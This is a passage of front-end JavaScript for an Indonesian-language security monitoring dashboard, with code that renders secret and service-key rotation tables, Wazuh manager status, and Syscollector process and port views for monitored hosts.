    return;
  }
  tbody.innerHTML = items.map(item => {
    let badgeHtml = `<span class="sev sev-normal">AKTIF</span>`;
    if (item.status === "default_lab_warning") {
      badgeHtml = `<span class="sev sev-warning">DEFAULT LAB (GANTI DI PRODUKSI)</span>`;
    } else if (item.status === "unconfigured") {
      badgeHtml = `<span class="sev border-slate-200 bg-slate-100 text-slate-500">BELUM DIATUR</span>`;
    }
    const actionHtml = item.mutable_via_ui && !readOnlyLocked
      ? `<button type="button" class="btn btn-sm btn-open-rotate-env" data-env="${escapeHtml(item.env_var)}" data-label="${escapeHtml(item.label)}">Rotasi Secret</button>`
      : `<span class="text-xs text-slate-400 mono">Terkunci Server</span>`;
    return `
      <tr>
        <td class="mono font-semibold text-slate-900">${escapeHtml(item.env_var)}<div class="text-[11.5px] font-sans font-normal text-slate-500">${escapeHtml(item.label)}</div></td>
        <td class="text-xs text-slate-600">${escapeHtml(item.scope)}</td>
        <td class="mono text-xs text-slate-700">${escapeHtml(item.masked_value)}</td>
        <td>${badgeHtml}</td>
        <td class="text-right">${actionHtml}</td>
      </tr>
    `;
  }).join("");

  tbody.querySelectorAll(".btn-open-rotate-env").forEach(btn => {
    btn.addEventListener("click", () => {
      openRotateEnvModal(btn.getAttribute("data-env"), btn.getAttribute("data-label"));
    });
  });
}

function renderServiceKeysTable(items) {
  const tbody = document.getElementById("tbody-service-keys");
  if (!tbody) return;
  if (!items.length) {
    tbody.innerHTML = `<tr><td colspan="6" class="text-center text-slate-500 py-8">Belum ada Service API Key internal. Gunakan formulir di atas untuk membuat kunci khusus monitoring/collector.</td></tr>`;
    return;
  }
  tbody.innerHTML = items.map(k => {
    const statusBadge = k.is_active
      ? `<span class="sev sev-normal">AKTIF</span>`
      : `<span class="sev border-slate-200 bg-slate-100 text-slate-500">DICABUT</span>`;
    const scopeCls = k.scope === "host_metrics_only"
      ? "sev border-blue-200 bg-blue-50 text-blue-700"
      : "sev border-indigo-200 bg-indigo-50 text-indigo-700";
    const lastUsed = k.last_used_at ? formatCompactTime(k.last_used_at) || k.last_used_at : "Belum dipakai";
    const btns = k.is_active
      ? `<div class="inline-flex gap-2">
           <button type="button" class="btn btn-sm btn-svckey-rotate" data-id="${escapeHtml(k.key_id)}" data-name="${escapeHtml(k.name)}">Rotasi</button>
           <button type="button" class="btn btn-sm btn-danger-empty btn-svckey-revoke" data-id="${escapeHtml(k.key_id)}" data-name="${escapeHtml(k.name)}">Cabut</button>
         </div>`
      : `<span class="text-xs text-slate-400 mono">Nonaktif</span>`;
    return `
      <tr>
        <td class="font-semibold text-slate-900">${escapeHtml(k.name)}<div class="text-[11px] mono font-normal text-slate-400">oleh ${escapeHtml(k.created_by)}</div></td>
        <td><span class="${scopeCls}">${escapeHtml(k.scope)}</span></td>
        <td class="mono text-xs text-slate-700">${escapeHtml(k.masked_key)}</td>
        <td class="mono text-xs text-slate-500">${escapeHtml(lastUsed)}</td>
        <td>${statusBadge}</td>
        <td class="text-right">${btns}</td>
      </tr>
    `;
  }).join("");

  tbody.querySelectorAll(".btn-svckey-rotate").forEach(btn => {
    btn.addEventListener("click", () => {
      openServiceKeyConfirmModal("rotate", btn.getAttribute("data-id"), btn.getAttribute("data-name"));
    });
  });
  tbody.querySelectorAll(".btn-svckey-revoke").forEach(btn => {
    btn.addEventListener("click", () => {
      openServiceKeyConfirmModal("revoke", btn.getAttribute("data-id"), btn.getAttribute("data-name"));
    });
  });
}

function openShowOnceModal(plaintextKey, record) {
  const modal = document.getElementById("modal-show-once");
  const input = document.getElementById("show-once-plaintext");
  const meta = document.getElementById("show-once-meta");
  if (input) input.value = plaintextKey || "";
  if (meta && record) {
    meta.textContent = `${record.name} · scope=${record.scope}`;
  }
  if (modal) {
    modal.classList.remove("hidden");
    modal.classList.add("flex");
  }
}

function closeShowOnceModal() {
  const modal = document.getElementById("modal-show-once");
  const input = document.getElementById("show-once-plaintext");
  if (input) input.value = "";
  if (modal) {
    modal.classList.add("hidden");
    modal.classList.remove("flex");
  }
}

function openRotateEnvModal(envVar, label) {
  const modal = document.getElementById("modal-rotate-env");
  document.getElementById("rotate-env-var").value = envVar || "";
  document.getElementById("rotate-env-label").textContent = `${envVar} (${label || ""})`;
  document.getElementById("rotate-env-value").value = "";
  if (modal) {
    modal.classList.remove("hidden");
    modal.classList.add("flex");
  }
}

function closeRotateEnvModal() {
  const modal = document.getElementById("modal-rotate-env");
  const valInput = document.getElementById("rotate-env-value");
  if (valInput) valInput.value = "";
  if (modal) {
    modal.classList.add("hidden");
    modal.classList.remove("flex");
  }
}

function openServiceKeyConfirmModal(action, keyId, keyName) {
  pendingSvcKeyAction = { action, keyId, keyName };
  const modal = document.getElementById("modal-confirm-svckey");
  const titleEl = document.getElementById("svckey-confirm-title");
  const bodyEl = document.getElementById("svckey-confirm-body");
  const execBtn = document.getElementById("btn-exec-svckey");
  if (action === "rotate") {
    if (titleEl) titleEl.textContent = "Rotasi Service API Key";
    if (bodyEl) bodyEl.innerHTML = `Kunci lama untuk <strong>${escapeHtml(keyName)}</strong> akan langsung dicabut dan diganti kunci baru (<em>Show-Once</em>). Skrip VM pemakai kunci lama perlu diperbarui.`;
    if (execBtn) execBtn.textContent = "Ya, Rotasi Kunci";
  } else {
    if (titleEl) titleEl.textContent = "Cabut Service API Key";
    if (bodyEl) bodyEl.innerHTML = `Cabut akses Service API Key <strong>${escapeHtml(keyName)}</strong> sekarang? Setiap permintaan menggunakan kunci ini akan langsung ditolak.`;
    if (execBtn) execBtn.textContent = "Ya, Cabut Kunci";
  }
  if (modal) {
    modal.classList.remove("hidden");
    modal.classList.add("flex");
  }
}

function closeServiceKeyConfirmModal() {
  pendingSvcKeyAction = null;
  const modal = document.getElementById("modal-confirm-svckey");
  if (modal) {
    modal.classList.add("hidden");
    modal.classList.remove("flex");
  }
}

function bindApiKeyHandlers() {
  document.getElementById("btn-refresh-apikeys")?.addEventListener("click", loadApiKeysInventory);
  document.getElementById("btn-close-show-once")?.addEventListener("click", closeShowOnceModal);
  document.getElementById("btn-close-show-once-x")?.addEventListener("click", closeShowOnceModal);
  document.getElementById("btn-cancel-rotate-env")?.addEventListener("click", closeRotateEnvModal);
  document.getElementById("btn-cancel-rotate-env-x")?.addEventListener("click", closeRotateEnvModal);
  document.getElementById("btn-cancel-svckey")?.addEventListener("click", closeServiceKeyConfirmModal);
  document.getElementById("btn-cancel-svckey-x")?.addEventListener("click", closeServiceKeyConfirmModal);

  document.getElementById("btn-copy-show-once")?.addEventListener("click", async () => {
    const val = document.getElementById("show-once-plaintext")?.value || "";
    if (!val) return;
    try {
      await navigator.clipboard.writeText(val);
      showToast("Service API Key disalin ke clipboard.", "success");
    } catch {
      showToast("Pilih teks dan salin manual (Ctrl+C).", "info");
    }
  });

  document.getElementById("form-create-svckey")?.addEventListener("submit", async e => {
    e.preventDefault();
    const nameInput = document.getElementById("svckey-name");
    const scopeSel = document.getElementById("svckey-scope");
    const btn = document.getElementById("btn-create-svckey");
    if (btn) btn.disabled = true;
    try {
      const res = await apiFetch(`${API_BASE}/system/service-keys`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          name: (nameInput?.value || "").trim(),
          scope: scopeSel?.value || "host_metrics_only"
        })
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      if (nameInput) nameInput.value = "";
      openShowOnceModal(data.plaintext_key, data.record);
      await loadApiKeysInventory();
    } catch (err) {
      showToast(`Gagal membuat Service Key: ${err.message}`, "error");
    } finally {
      if (btn) btn.disabled = false;
    }
  });

  document.getElementById("form-rotate-env")?.addEventListener("submit", async e => {
    e.preventDefault();
    const envVar = document.getElementById("rotate-env-var")?.value || "";
    const newVal = document.getElementById("rotate-env-value")?.value || "";
    const btn = document.getElementById("btn-submit-rotate-env");
    if (btn) btn.disabled = true;
    try {
      const res = await apiFetch(`${API_BASE}/system/api-keys/rotate-env`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ updates: { [envVar]: newVal } })
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      closeRotateEnvModal();
      showToast(data.message || `Secret ${envVar} dirotasi.`, "success");
      await loadApiKeysInventory();
    } catch (err) {
      showToast(`Rotasi secret gagal: ${err.message}`, "error");
    } finally {
      if (btn) btn.disabled = false;
    }
  });

  document.getElementById("btn-exec-svckey")?.addEventListener("click", async () => {
    if (!pendingSvcKeyAction) return;
    const { action, keyId } = pendingSvcKeyAction;
    const btn = document.getElementById("btn-exec-svckey");
    if (btn) btn.disabled = true;
    try {
      const endpoint = action === "rotate"
        ? `${API_BASE}/system/service-keys/${encodeURIComponent(keyId)}/rotate`
        : `${API_BASE}/system/service-keys/${encodeURIComponent(keyId)}/revoke`;
      const res = await apiFetch(endpoint, { method: "POST" });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      closeServiceKeyConfirmModal();
      if (action === "rotate" && data.plaintext_key) {
        openShowOnceModal(data.plaintext_key, data.record);
      } else {
        showToast(data.message || "Service Key diperbarui.", "success");
      }
      await loadApiKeysInventory();
    } catch (err) {
      showToast(`Operasi gagal: ${err.message}`, "error");
    } finally {
      if (btn) btn.disabled = false;
    }
  });
}

function formatDurationSeconds(totalSec) {
  const sec = Number(totalSec);
  if (!Number.isFinite(sec) || sec < 0) return "--";
  const d = Math.floor(sec / 86400);
  const h = Math.floor((sec % 86400) / 3600);
  const m = Math.floor((sec % 3600) / 60);
  if (d > 0) return `${d}h ${h}j ${m}m`;
  if (h > 0) return `${h}j ${m}m`;
  return `${m}m ${Math.floor(sec % 60)}d`;
}

async function loadSystemResources(silent = false) {
  try {
    lastResourcesFetchAt = Date.now();
    const selHost = document.getElementById("res-history-host")?.value || "";
    const qs = selHost
      ? `?host_name=${encodeURIComponent(selHost)}&history_limit=36&record_local=1`
      : "?history_limit=36&record_local=1";
    const res = await apiFetch(`${API_BASE}/system/resources${qs}`);
    const data = await res.json();
    if (!res.ok) throw new Error(formatSystemEndpointError(res, data));

    const updatedEl = document.getElementById("resources-last-updated");
    if (updatedEl) {
      updatedEl.textContent = `Terakhir dimuat: ${new Date().toLocaleTimeString("id-ID")}`;
    }

    renderResourceAlerts(data.alerts || []);
    const l1 = data.layer_1 || {};
    lastLocalBackendMeta = l1.local_backend || null;
    renderLocalBackendMetrics(l1.local_backend || {});
    renderWazuhObservability(l1.wazuh_observability || {});
    const l2 = data.layer_2 || {};
    renderHeartbeatHosts(l2.heartbeats || [], l2.selected_history_host);
    renderResourceTrendChart(l2.history || [], l2.selected_history_host);
  } catch (err) {
    if (!silent) showToast(`Gagal memuat metrik resource: ${err.message}`, "error");
  }
}

function renderResourceAlerts(alerts) {
  const box = document.getElementById("resources-alerts-box");
  if (!box) return;
  if (!alerts.length) {
    box.innerHTML = `
      <div class="panel p-4 bg-emerald-50/70 border-emerald-200 flex items-center gap-3 text-xs text-emerald-800">
        <span class="w-2.5 h-2.5 rounded-full bg-emerald-500 shrink-0"></span>
        <span><strong>Kapasitas Sehat:</strong> Seluruh metrik RAM, Swap, Disk, dan ukuran log Wazuh berada di bawah ambang peringatan Day-2.</span>
      </div>
    `;
    return;
  }
  box.innerHTML = alerts.map(a => {
    const isCrit = a.level === "CRITICAL";
    const cls = isCrit ? "bg-red-50 border-red-200 text-red-800" : "bg-amber-50 border-amber-200 text-amber-800";
    const dot = isCrit ? "bg-red-500" : "bg-amber-500";
    return `
      <div class="panel p-4 ${cls} flex items-center justify-between gap-3 text-xs">
        <div class="flex items-center gap-3">
          <span class="w-2.5 h-2.5 rounded-full ${dot} shrink-0"></span>
          <span><strong>${escapeHtml(a.level)}</strong> · ${escapeHtml(a.message)}</span>
        </div>
        <span class="mono font-semibold shrink-0">${escapeHtml(String(a.value))} (batas ${escapeHtml(String(a.threshold))})</span>
      </div>
    `;
  }).join("");
}

function renderLocalBackendMetrics(m) {
  document.getElementById("res-local-host-label").textContent = `${m.host_name || "backend"} · ${m.platform_release || "--"} · Python ${m.python_version || ""}`;
  document.getElementById("res-local-cpu").textContent = m.cpu_percent !== undefined ? `${Number(m.cpu_percent).toFixed(1)}%` : "--%";
  const loadTxt = m.load_avg_1m !== null && m.load_avg_1m !== undefined ? ` · load ${m.load_avg_1m}` : "";
  document.getElementById("res-local-cpu-sub").textContent = `${m.cpu_cores || "--"} vCPU / Core${loadTxt}`;

  document.getElementById("res-local-ram").textContent = m.ram_percent !== undefined ? `${Number(m.ram_percent).toFixed(1)}%` : "--%";
  document.getElementById("res-local-ram-sub").textContent = `${Math.round(m.ram_used_mb || 0)} / ${Math.round(m.ram_total_mb || 0)} MB (Swap ${Number(m.swap_percent || 0).toFixed(0)}%)`;

  document.getElementById("res-local-disk").textContent = m.disk_percent !== undefined ? `${Number(m.disk_percent).toFixed(1)}%` : "--%";
  document.getElementById("res-local-disk-sub").textContent = `${Number(m.disk_used_gb || 0).toFixed(1)} / ${Number(m.disk_total_gb || 0).toFixed(1)} GB`;

  document.getElementById("res-local-db").textContent = `${Number(m.db_size_mb || 0).toFixed(2)} MB`;
  document.getElementById("res-local-uptime").textContent = `Uptime proses: ${formatDurationSeconds(m.uptime_sec)}`;
}

let lastSyscollectorAgents = [];
let lastLocalBackendMeta = null;
let activeSyscollectorAgentId = null;
let activeProcInspectorTarget = null;
let activeSyscollectorTab = "apps";
let activeSyscollectorData = null;

function renderWazuhObservability(obs) {
  const metaEl = document.getElementById("res-wazuh-meta");
  const badgeEl = document.getElementById("res-wazuh-badge");
  const daemonsEl = document.getElementById("res-wazuh-daemons");
  const tbody = document.getElementById("tbody-syscollector");

  const mgr = obs.manager || {};
  if (obs.connected) {
    if (metaEl) metaEl.textContent = `${mgr.version || "Wazuh Manager"} · ${mgr.running_daemons || 0}/${mgr.total_daemons || 0} daemon aktif`;
    if (badgeEl) {
      badgeEl.textContent = "TERHUBUNG";
      badgeEl.className = "sev sev-normal";
    }
    const entries = Object.entries(mgr.daemons || {});
    if (daemonsEl) {
      daemonsEl.innerHTML = entries.length
        ? entries.map(([dName, dState]) => {
            const ok = String(dState).toLowerCase() === "running";
            const cls = ok ? "bg-emerald-50 border-emerald-200 text-emerald-700" : "bg-red-50 border-red-200 text-red-700";
            return `<span class="mono text-[11px] px-2.5 py-1 rounded-lg border ${cls}">${escapeHtml(dName)}: ${escapeHtml(String(dState))}</span>`;
          }).join("")
        : `<span class="text-xs text-slate-500">Tidak ada info daemon.</span>`;
    }
  } else {
    if (metaEl) metaEl.textContent = obs.detail || "Wazuh REST API offline / belum dikonfigurasi";
    if (badgeEl) {
      badgeEl.textContent = "OFFLINE";
      badgeEl.className = "sev border-slate-200 bg-slate-100 text-slate-500";
    }
    if (daemonsEl) daemonsEl.innerHTML = `<span class="text-xs text-slate-500">${escapeHtml(obs.detail || "Wazuh Manager tidak terjangkau.")}</span>`;
  }

  if (!tbody) return;
  const agents = obs.syscollector_agents || [];
  lastSyscollectorAgents = agents;
  if (!agents.length) {
    tbody.innerHTML = `<tr><td colspan="6" class="text-center text-slate-500 py-8">${escapeHtml(obs.connected ? "Belum ada data Syscollector agent." : "Wazuh API offline — inventaris Syscollector tidak tersedia.")}</td></tr>`;
    return;
  }
  tbody.innerHTML = agents.map(ag => {
    const isOnline = ag.is_online !== undefined ? Boolean(ag.is_online) : ag.wazuh_status === "active";
    const statusPill = isOnline
      ? `<span class="sev sev-normal">ON</span>`
      : `<span class="sev border-slate-200 bg-slate-100 text-slate-500">OFF</span>`;
    const cpuTxt = ag.cpu_cores ? `${ag.cpu_cores} Core${ag.cpu_name ? ` · ${escapeHtml(ag.cpu_name)}` : ""}` : "--";
    const ramTxt = ag.ram_total_mb
      ? `${Math.round(ag.ram_used_mb || 0)} / ${Math.round(ag.ram_total_mb)} MB (${Number(ag.ram_percent || 0).toFixed(0)}%)`
      : (ag.syscollector_available ? "--" : "Belum tersinkron");
    const numId = escapeHtml(String(ag.wazuh_numeric_id || ""));
    return `
      <tr class="cursor-pointer hover:bg-blue-50/50 transition-colors" data-syscollector-id="${numId}" title="Klik untuk melihat proses & port yang menggunakan resource">
        <td>
          <div class="font-semibold text-slate-900">${escapeHtml(ag.agent_name)}</div>
          <div class="mono text-[11px] text-slate-500">ID ${numId} · ${escapeHtml(ag.ip_address)}</div>
        </td>
        <td>${statusPill}</td>
        <td><div class="flex items-center gap-2">${osBadgeHtml(ag.os_family)}<span class="text-xs text-slate-600">${escapeHtml(ag.os_label || "")}</span></div></td>
        <td class="text-xs text-slate-700">${cpuTxt}</td>
        <td class="mono text-xs text-slate-700">${escapeHtml(ramTxt)}</td>
        <td class="text-right">
          <button type="button" class="btn btn-sm py-1 px-2.5 text-[11.5px] text-blue-700 border-blue-200 bg-blue-50/70 hover:bg-blue-100" data-syscollector-id="${numId}">
            Lihat Proses →
          </button>
        </td>
      </tr>
    `;
  }).join("");
}

function closeSyscollectorProcModal() {
  activeSyscollectorAgentId = null;
  activeProcInspectorTarget = null;
  const modal = document.getElementById("modal-syscollector-proc");
  if (modal) {
    modal.classList.add("hidden");
    modal.classList.remove("flex");
  }
}

function setSyscollectorProcTab(tabName) {
  activeSyscollectorTab = tabName || "apps";
  document.querySelectorAll(".sysproc-tab-btn").forEach(btn => {
    const active = btn.getAttribute("data-sysproc-tab") === activeSyscollectorTab;
    btn.classList.toggle("btn-primary", active);
  });
  const sortEl = document.getElementById("sysproc-sort");
  if (sortEl) sortEl.classList.toggle("hidden", activeSyscollectorTab === "ports");
  renderSyscollectorProcBody();
}

function renderSyscollectorProcBody() {
  const body = document.getElementById("sysproc-body");
  if (!body) return;
  if (!activeSyscollectorData) {
    body.innerHTML = `<div class="p-8 text-center text-sm text-slate-500">Memuat data Syscollector...</div>`;
    return;
  }
  const data = activeSyscollectorData;
  if (!data.connected) {
    body.innerHTML = `<div class="p-8 text-center text-sm text-red-600">${escapeHtml(data.detail || "Gagal terhubung ke Wazuh Manager API (:55000).")}</div>`;
    return;
  }

  const q = (document.getElementById("sysproc-search")?.value || "").trim().toLowerCase();

  if (activeSyscollectorTab === "ports") {
    const ports = (data.ports || []).filter(p => {
      if (!q) return true;
      return `${p.protocol} ${p.local_ip}:${p.local_port} ${p.state} ${p.process} ${p.pid}`.toLowerCase().includes(q);
    });
    if (!ports.length) {
      body.innerHTML = `<div class="p-8 text-center text-sm text-slate-500">Tidak ada port aktif / listening ditemukan pada snapshot terakhir.</div>`;
      return;
    }
    body.innerHTML = `
      <table class="tbl">
        <thead>
          <tr><th>Protokol</th><th>Alamat &amp; Port</th><th>Status</th><th>Proses</th><th>PID</th></tr>
        </thead>
        <tbody>
          ${ports.map(p => `
            <tr>
              <td class="mono text-xs font-semibold text-slate-700">${escapeHtml(p.protocol || "-")}</td>
              <td class="mono text-xs text-slate-900">${escapeHtml(p.local_ip)}:${escapeHtml(String(p.local_port))}</td>
              <td><span class="sev ${(p.state === "LISTENING" || p.state === "LISTEN") ? "sev-normal" : "border-slate-200 bg-slate-100 text-slate-600"}">${escapeHtml(p.state || "-")}</span></td>
              <td class="mono text-xs text-slate-800 font-medium">${escapeHtml(p.process || "-")}</td>
              <td class="mono text-xs text-slate-500">${escapeHtml(p.pid || "-")}</td>
            </tr>
          `).join("")}
        </tbody>
      </table>
    `;
    return;
  }

  if (activeSyscollectorTab === "pids") {
    const procs = (data.processes || []).filter(p => {
      if (!q) return true;
      return `${p.name} ${p.pid} ${p.user} ${p.cmd}`.toLowerCase().includes(q);
    });
    if (!procs.length) {
      const emptyMsg = data.source && String(data.source).endsWith("_local")
        ? `Tidak ada proses host yang cocok${q ? ` untuk "${escapeHtml(q)}"` : ""} pada pembacaan lokal VPS.`
        : `Tidak ada proses yang cocok${q ? ` untuk "${escapeHtml(q)}"` : ""}. Pastikan &lt;processes&gt;yes&lt;/processes&gt; aktif di agent.`;
      body.innerHTML = `<div class="p-8 text-center text-sm text-slate-500">${emptyMsg}</div>`;
      return;
    }
    body.innerHTML = `
      <table class="tbl">
        <thead>
          <tr><th>Proses &amp; Command</th><th>User / State</th><th class="text-right">RAM (RSS)</th><th class="text-right">Virtual Mem</th><th class="text-right">CPU Time</th></tr>
        </thead>
        <tbody>
          ${procs.map(p => {
            const pct = p.ram_percent_host !== null && p.ram_percent_host !== undefined ? `${Number(p.ram_percent_host).toFixed(1)}%` : "--";
            return `
              <tr>
                <td class="max-w-[340px]">
                  <div class="flex items-center gap-2">
                    <span class="font-semibold text-slate-900">${escapeHtml(p.name)}</span>
                    <span class="mono text-[11px] px-1.5 py-0.5 rounded bg-slate-100 text-slate-600">PID ${escapeHtml(p.pid || "?")}</span>
                  </div>
                  <div class="mono text-[11px] text-slate-500 truncate mt-0.5" title="${escapeHtml(p.cmd || "")}">${escapeHtml(p.cmd || "-")}</div>
                </td>
                <td class="text-xs text-slate-600">
                  <div class="mono">${escapeHtml(p.user || "-")}</div>
                  <div class="text-[11px] text-slate-400">state: ${escapeHtml(p.state || "-")} · ppid: ${escapeHtml(p.ppid || "-")}</div>
                </td>
                <td class="text-right mono text-xs">
                  <div class="font-semibold text-slate-900">${Number(p.resident_mb || 0).toFixed(1)} MB</div>
                  <div class="text-[11px] text-slate-500">${pct} RAM</div>
                </td>
                <td class="text-right mono text-xs text-slate-600">${Number(p.vm_size_mb || 0).toFixed(1)} MB</td>
                <td class="text-right mono text-xs text-slate-700" title="utime=${p.utime}, stime=${p.stime}">
                  ${p.cpu_percent !== null && p.cpu_percent !== undefined ? `<span class="font-semibold text-slate-900">${Number(p.cpu_percent).toFixed(1)}%</span> <span class="text-slate-400">(${Number(p.cpu_ticks || 0).toLocaleString("id-ID")}t)</span>` : `${Number(p.cpu_ticks || 0).toLocaleString("id-ID")} ticks`}
                </td>
              </tr>
            `;
          }).join("")}
        </tbody>
      </table>
    `;
    return;
  }

  // Default tab: "apps" (Ringkasan Top Aplikasi)
  const apps = (data.top_applications || []).filter(g => {
    if (!q) return true;
    return `${g.name} ${(g.users || []).join(" ")} ${g.sample_cmd || ""}`.toLowerCase().includes(q);
  });
  if (!apps.length) {
    const emptyMsg = data.source && String(data.source).endsWith("_local")
      ? `Belum ada proses yang dapat dibaca pada host VPS${q ? ` untuk filter "${escapeHtml(q)}"` : ""}.`
      : "Belum ada inventaris proses dari Syscollector endpoint ini. Tunggu siklus scan berikutnya (atau pastikan &lt;processes&gt;yes&lt;/processes&gt; aktif).";
    body.innerHTML = `<div class="p-8 text-center text-sm text-slate-500">${emptyMsg}</div>`;
    return;
  }
  body.innerHTML = `
    <table class="tbl">
      <thead>
        <tr><th>Aplikasi / Nama Proses</th><th>Instance</th><th>Pemakaian RAM (RSS)</th><th class="text-right">Virtual Mem</th><th class="text-right">CPU Time</th></tr>
      </thead>
      <tbody>
        ${apps.map(g => {
          const pctNum = Number(g.total_ram_percent_host || 0);
          const barW = Math.max(2, Math.min(100, pctNum));
          const barCls = pctNum >= 25 ? "bg-red-500" : pctNum >= 10 ? "bg-amber-500" : "bg-blue-500";
          const pctTxt = g.total_ram_percent_host !== null && g.total_ram_percent_host !== undefined ? `${pctNum.toFixed(1)}%` : "--";
          return `
            <tr class="cursor-pointer hover:bg-slate-50" data-filter-app="${escapeHtml(g.name)}" title="Klik untuk melihat seluruh PID milik ${escapeHtml(g.name)}">
              <td class="max-w-[300px]">
                <div class="font-semibold text-slate-900">${escapeHtml(g.name)}</div>
                <div class="mono text-[11px] text-slate-500 truncate mt-0.5" title="${escapeHtml(g.sample_cmd || "")}">${escapeHtml(g.sample_cmd || "-")}</div>
              </td>
              <td><span class="mono text-xs px-2 py-0.5 rounded-full bg-slate-100 text-slate-700 font-semibold">${Number(g.instances || 1)}x</span></td>
              <td class="min-w-[170px]">
                <div class="flex items-center justify-between mono text-xs">
                  <span class="font-semibold text-slate-900">${Number(g.total_resident_mb || 0).toFixed(1)} MB</span>
                  <span class="text-slate-500">${pctTxt}</span>
                </div>
                <div class="w-full h-1.5 rounded-full bg-slate-100 overflow-hidden mt-1">
                  <div class="h-full ${barCls}" style="width:${barW}%"></div>
                </div>
              </td>
              <td class="text-right mono text-xs text-slate-600">${Number(g.total_vm_size_mb || 0).toFixed(1)} MB</td>
              <td class="text-right mono text-xs text-slate-700">
                ${g.total_cpu_percent !== null && g.total_cpu_percent !== undefined ? `<span class="font-semibold text-slate-900">${Number(g.total_cpu_percent).toFixed(1)}%</span> <span class="text-slate-400">(${Number(g.total_cpu_ticks || 0).toLocaleString("id-ID")}t)</span>` : `${Number(g.total_cpu_ticks || 0).toLocaleString("id-ID")} ticks`}
              </td>
            </tr>
          `;
        }).join("")}
      </tbody>
    </table>
  `;
}

async function openProcessInspectorModal(target) {
  if (!target || !target.mode) return;
  const targetKey = target.mode === "local" ? "local" : `sys:${String(target.numId || "").trim()}`;
  const isSwitchingTarget = targetKey !== activeSyscollectorAgentId;
  activeSyscollectorAgentId = targetKey;
  activeProcInspectorTarget = target;

  if (isSwitchingTarget) {
    activeSyscollectorData = null;
    const searchEl = document.getElementById("sysproc-search");
    if (searchEl) searchEl.value = "";
    activeSyscollectorTab = "apps";
    document.querySelectorAll(".sysproc-tab-btn").forEach(btn => {
      btn.classList.toggle("btn-primary", btn.getAttribute("data-sysproc-tab") === "apps");
    });
    const sortEl = document.getElementById("sysproc-sort");
    if (sortEl) sortEl.classList.remove("hidden");
  }

  const isLocal = target.mode === "local";
  const cached = isLocal
    ? (lastLocalBackendMeta || {})
    : (lastSyscollectorAgents.find(a => String(a.wazuh_numeric_id) === String(target.numId || "")) || {});

  const modal = document.getElementById("modal-syscollector-proc");
  const titleEl = document.getElementById("sysproc-title");
  const subEl = document.getElementById("sysproc-subtitle");
  const badgeEl = document.getElementById("sysproc-status-badge");
  const bannerEl = document.getElementById("sysproc-banner");
  const summaryEl = document.getElementById("sysproc-summary");
  const bodyEl = document.getElementById("sysproc-body");
  const noteEl = document.getElementById("sysproc-source-note");

  const initialName = isLocal
    ? (target.hostLabel || cached.host_name || "manager")
    : (cached.agent_name || `Agent ${target.numId}`);
  if (titleEl) titleEl.textContent = `${initialName} · Sumber Pemakaian Resource`;
  if (subEl) {
    subEl.textContent = isLocal
      ? `Node Lokal (psutil real-time) · ${cached.platform_release || "--"}`
      : `ID ${target.numId} · ${cached.ip_address || "--"} · ${cached.os_label || cached.os_family || "--"}`;
  }
  if (badgeEl) {
    const on = isLocal ? true : Boolean(cached.is_online);
    badgeEl.textContent = on ? "ON" : "OFF";
    badgeEl.className = on ? "sev sev-normal" : "sev border-slate-200 bg-slate-100 text-slate-500";
  }
  if (bannerEl) bannerEl.className = "hidden";
  if (summaryEl) {
    summaryEl.textContent = isLocal
      ? "Mengambil metrik proses & port real-time VPS via psutil..."
      : "Menarik daftar proses dari Wazuh Syscollector (:55000)...";
  }
  if (noteEl) {
    noteEl.innerHTML = isLocal
      ? `Data ditarik read-only langsung dari host VPS (<span class="mono">psutil real-time · /api/v1/system/local/processes</span>) · klik nama aplikasi untuk melihat daftar PID.`
      : `Data ditarik read-only dari Wazuh Manager API (<span class="mono">:55000/syscollector/&lt;id&gt;/processes</span>) · klik nama aplikasi untuk melihat daftar PID.`;
  }
  if (bodyEl) bodyEl.innerHTML = `<div class="p-8 text-center text-sm text-slate-500">Memuat proses &amp; port host...</div>`;

  if (modal) {
    modal.classList.remove("hidden");
    modal.classList.add("flex");
  }

  try {
    const sortBy = document.getElementById("sysproc-sort")?.value || "resident";
    const url = isLocal
      ? `${API_BASE}/system/local/processes?limit=40&sort_by=${encodeURIComponent(sortBy)}`
      : `${API_BASE}/system/syscollector/${encodeURIComponent(String(target.numId || ""))}/processes?limit=40&sort_by=${encodeURIComponent(sortBy)}`;
    const res = await apiFetch(url);
    const data = await res.json();
    if (!res.ok) throw new Error(formatSystemEndpointError(res, data));
    if (activeSyscollectorAgentId !== targetKey) return;

    activeSyscollectorData = data;
    const ag = data.agent || {};
    const on = isLocal ? true : (ag.is_online !== undefined ? Boolean(ag.is_online) : Boolean(cached.is_online));
    if (titleEl) titleEl.textContent = `${ag.agent_name || initialName} · Sumber Pemakaian Resource`;
    if (subEl) {
      const scanTxt = data.scan_time ? `Snapshot: ${formatCompactTime(data.scan_time)}` : "Snapshot: --";
      const engineLabel = data.source === "procfs_local" ? "procfs /proc real-time" : "psutil real-time";
      subEl.textContent = isLocal
        ? `VPS Manager (${ag.cpu_cores || "--"} Core · ${engineLabel}) · ${scanTxt}`
        : `ID ${target.numId} · ${ag.ip_address || cached.ip_address || "--"} · ${cached.os_label || ag.os_family || "--"} · ${scanTxt}`;
    }
    if (badgeEl) {
      badgeEl.textContent = on ? "ON" : "OFF";
      badgeEl.className = on ? "sev sev-normal" : "sev border-slate-200 bg-slate-100 text-slate-500";
    }
    if (bannerEl) {
      if (!on) {
        bannerEl.textContent = "Endpoint berstatus OFF — data di bawah adalah snapshot proses terakhir yang tersimpan di Wazuh Manager sebelum VM/agent dimatikan.";
        bannerEl.className = "px-5 py-2.5 text-xs border-b bg-amber-50 border-amber-200 text-amber-800 shrink-0";
      } else {
        bannerEl.className = "hidden";
      }
    }
    if (summaryEl) {
      const totalRam = ag.ram_total_mb ? `${Math.round(ag.ram_used_mb || 0)} / ${Math.round(ag.ram_total_mb)} MB (${Number(ag.ram_percent || 0).toFixed(0)}%)` : "--";
      summaryEl.innerHTML = `
        <span><strong>${Number(data.total_processes || 0)}</strong> proses aktif terlacak · Total RSS daftar: <span class="mono font-semibold">${Number(data.tracked_processes_ram_mb || 0).toFixed(1)} MB</span> · RAM Host: <span class="mono">${escapeHtml(totalRam)}</span></span>
